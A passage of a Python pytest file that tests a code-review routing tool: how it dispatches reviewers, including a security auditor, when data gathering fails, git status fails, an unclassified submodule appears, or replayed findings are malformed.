    monkeypatch.setattr(pr, "gather", boom)
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL)
    assert "the route could not be computed (KeyError: 'surprise')" in out.err
    assert [e["status"] for e in repo.panel()] == ["dispatched"] * 6
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0  # nothing skipped, so nothing stale

    def usage(*a, **kw):
        raise pr.UsageError("bad input")
    monkeypatch.setattr(pr, "gather", usage)
    before = repo.state.read_text()
    rc, out = repo.run("route", capsys=capsys)
    assert rc == 2 and "bad input" in out.err and repo.state.read_text() == before


def test_git_status_failure_dispatches_everyone(tmp_path, capsys, monkeypatch):
    """D12: a `git status` that fails is never a clean tree: route dispatches everyone with
    the reason, and check reports it."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    assert SECURITY in _skipped(repo, capsys)  # benign
    _failing_git(monkeypatch, "status", "fatal: index file corrupt")
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL)
    why = "the work tree status could not be read (fatal: index file corrupt)"
    assert why in out.err
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and out.out.splitlines()[0] == "panel check: r1 " + why


def test_submodule_is_unclassified(tmp_path, capsys):
    """D13: a gitlink (mode 160000) is a path no rule classifies: everyone is dispatched."""
    repo = Repo(tmp_path, {})
    sha = git(repo.root, "rev-parse", "HEAD").strip()
    write(repo.root, "docs/guide.md", DOC.replace("Some words.\n", "Other.\n"))
    git(repo.root, "add", "docs/guide.md")
    # A gitlink with no checkout on disk (`add -A` would drop it): stage it directly.
    git(repo.root, "update-index", "--add", "--cacheinfo", "160000,%s,vendor/lib" % sha)
    git(repo.root, "commit", "-q", "-m", "submodule and docs")
    os.makedirs(os.path.join(str(repo.root), "vendor", "lib"))  # an uninitialised submodule
    assert "160000" in git(repo.root, "ls-tree", "HEAD", "vendor/lib")
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL)
    assert "vendor/lib is a path no rule classifies (BR-3)" in out.err
    # Benign: the docs edit alone skips.
    benign = Repo(tmp_path, {}, name="benign").change(edit_guide())
    assert SECURITY in _skipped(benign, capsys)


def test_replay_edges(tmp_path, capsys):
    """D14: a finding with no raisedBy is never lost; the verdict is matched in any case."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    panel = _panel_file(tmp_path, [
        {"ref": "E1", "raisedBy": [], "verdict": "upheld"},
        {"ref": "E2", "verdict": "upheld"},
        {"ref": "E3", "raisedBy": "", "verdict": "upheld"},
        {"ref": "E4", "raisedBy": ["security-auditor"], "verdict": "UPHELD"},
        {"ref": "E5", "raisedBy": "security", "verdict": "Upheld"},
        {"ref": "E6", "raisedBy": ["security-auditor"], "verdict": "rejected"},
        {"ref": "E7", "raisedBy": [None, 3], "verdict": "upheld"},
        "not a finding",
    ])
    rc = pr.main(["replay", "--panel", str(panel), "--root", str(repo.root), "--base", "main",
                  "--head", "feat"])
    out = capsys.readouterr().out.splitlines()
    assert rc == 1
    lost = [ln for ln in out if ln.startswith("lost ")]
    assert lost == ["lost E4 security-auditor security-prose-only",
                    "lost E5 security-auditor security-prose-only"]
    # Benign: only empty or non-upheld findings lose nothing.
    only = _panel_file(tmp_path, [{"ref": "E1", "raisedBy": [], "verdict": "UPHELD"},
                                  {"ref": "E6", "raisedBy": ["security"], "verdict": "Rejected"}])
    rc = pr.main(["replay", "--panel", str(only), "--root", str(repo.root), "--base", "main",
                  "--head", "feat"])
    assert rc == 0 and "lost" not in capsys.readouterr().out
